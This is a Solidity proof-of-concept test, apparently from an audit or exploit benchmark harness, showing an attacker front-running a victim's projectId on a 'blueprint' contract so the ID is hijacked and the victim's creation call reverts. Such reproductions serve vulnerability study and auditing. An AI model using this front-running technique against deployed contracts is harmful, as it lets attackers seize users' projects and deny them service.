// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_334_L07b1_r2 is ExhibitHarness {
    function _data(bytes32 pid, string memory p, string memory u) internal pure returns (bytes memory) {
        return abi.encodeWithSignature(
            "createProjectIDAndProposalRequest(bytes32,string,string)", pid, p, u
        );
    }

    function exploit() internal override {
        address victim = address(0xCAFE);
        address attacker = address(0xB0B);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        bytes32 pidA = keccak256("probeProjectA");
        bytes32 pidV = keccak256("victimProject");

        // Probe before: legitimate fresh project creation succeeds.
        vm.prank(victim);
        bool okBefore = _probe("projectCreation", address(blueprint), _data(pidA, "recA", "urlA"));
        assertTrue(okBefore, "legit creation should succeed before attack");

        // Attacker front-runs the victim's pending projectId and claims it.
        uint256 g0 = gasleft();
        vm.prank(attacker);
        blueprint.createProjectIDAndProposalRequest(pidV, "attackerRec", "attackerURL");
        uint256 gasUsed = g0 - gasleft();
        _impact("gas_cost", gasUsed);

        // Attacker now owns the hijacked projectId.
        assertEq(blueprint.getLatestUserProjectID(attacker), pidV, "attacker should own hijacked project");

        // Probe after: victim's fresh creation of the same projectId now reverts.
        vm.prank(victim);
        bool okAfter = _probe("projectCreation", address(blueprint), _data(pidV, "victimRec", "victimURL"));
        assertFalse(okAfter, "victim creation should be blocked after front-run");

        _impact("dos_blocked", 1);
    }
}

